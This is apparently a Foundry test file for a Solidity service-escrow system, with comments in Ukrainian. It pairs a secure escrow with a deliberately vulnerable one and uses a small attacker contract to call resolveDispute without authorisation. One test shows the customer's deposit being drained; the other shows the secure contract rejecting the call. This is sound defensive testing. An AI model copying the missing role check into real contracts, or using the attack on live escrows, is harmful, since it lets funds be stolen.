// SPDX-License-Identifier: MIT
pragma solidity ^0.8.39;

import {Test} from "forge-std/Test.sol";
import {IAccessControl} from "@openzeppelin/contracts/access/IAccessControl.sol";
import {PaymentToken} from "./PaymentToken.sol";
import {ReputationRegistry} from "./ReputationRegistry.sol";
import {ServiceEscrow} from "./ServiceEscrow.sol";
import {VulnerableServiceEscrow} from "./VulnerableServiceEscrow.t.sol";

interface IDisputeResolver {
    function resolveDispute(
        uint256 dealId,
        uint256 providerBps
    ) external;
}

/// @notice Контракт-атакувальник для локального тестування.
contract UnauthorizedResolver {
    function attack(address target, uint256 dealId) external {
        IDisputeResolver(target).resolveDispute(dealId, 10000);
    }
}

contract SecurityAttackTest is Test {
    PaymentToken private token;
    ReputationRegistry private registry;
    ServiceEscrow private secure;
    VulnerableServiceEscrow private vulnerable;
    UnauthorizedResolver private attacker;

    address private customer;
    address private provider;
    address private arbiter;

    uint256 private constant DEPOSIT = 100 ether;

    function setUp() public {
        customer = makeAddr("customer");
        provider = makeAddr("provider");
        arbiter = makeAddr("arbiter");

        token = new PaymentToken(address(this));
        registry = new ReputationRegistry(address(this));

        secure = new ServiceEscrow(
            address(token),
            address(registry),
            address(this),
            arbiter,
            2 days
        );

        vulnerable = new VulnerableServiceEscrow(
            address(token),
            address(registry),
            address(this),
            arbiter,
            2 days
        );

        attacker = new UnauthorizedResolver();

        registry.grantRole(
            registry.ESCROW_ROLE(), address(secure)
        );

        registry.grantRole(
            registry.ESCROW_ROLE(), address(vulnerable)
        );

        vm.prank(customer);
        registry.register();

        vm.prank(provider);
        registry.register();

        token.mint(customer, DEPOSIT);

        vm.startPrank(customer);

        token.approve(address(secure), DEPOSIT);
        token.approve(address(vulnerable), DEPOSIT);

        vm.stopPrank();
    }

    /// @notice Демонструє несанкціоноване отримання депозиту.
    function test_AttackSucceedsOnVulnerableContract() public {
        vm.prank(customer);

        uint256 id = vulnerable.createDeal(
            provider,
            DEPOSIT,
            block.timestamp + 1 hours,
            "Test service"
        );

        vm.prank(provider);
        vulnerable.markDelivered(id);

        vm.prank(customer);
        vulnerable.openDispute(id);

        vm.prank(provider);
        attacker.attack(address(vulnerable), id);

        assertEq(
            vulnerable.pendingWithdrawals(provider),
            DEPOSIT
        );

        vm.prank(provider);
        vulnerable.withdraw();

        assertEq(token.balanceOf(provider), DEPOSIT);
        assertEq(token.balanceOf(customer), 0);
        assertEq(token.balanceOf(address(vulnerable)), 0);
    }

    /// @notice Демонструє відхилення аналогічної атаки.
    function test_AttackFailsOnSecureContract() public {
        vm.prank(customer);

        uint256 id = secure.createDeal(
            provider,
            DEPOSIT,
            block.timestamp + 1 hours,
            "Test service"
        );

        vm.prank(provider);
        secure.markDelivered(id);

        vm.prank(customer);
        secure.openDispute(id);

        vm.expectRevert(
            abi.encodeWithSelector(
                IAccessControl.AccessControlUnauthorizedAccount.selector,
                address(attacker),
                secure.ARBITER_ROLE()
            )
        );

        vm.prank(provider);
        attacker.attack(address(secure), id);

        assertEq(token.balanceOf(provider), 0);
        assertEq(token.balanceOf(address(secure)), DEPOSIT);
        assertEq(secure.pendingWithdrawals(provider), 0);

        assertEq(
            uint256(secure.getDeal(id).status),
            uint256(ServiceEscrow.Status.Disputed)
        );

        // Законне вирішення спору арбітром.
        vm.prank(arbiter);
        secure.resolveDispute(id, 0);

        vm.prank(customer);
        secure.withdraw();

        assertEq(token.balanceOf(customer), DEPOSIT);
        assertEq(token.balanceOf(provider), 0);
    }
}
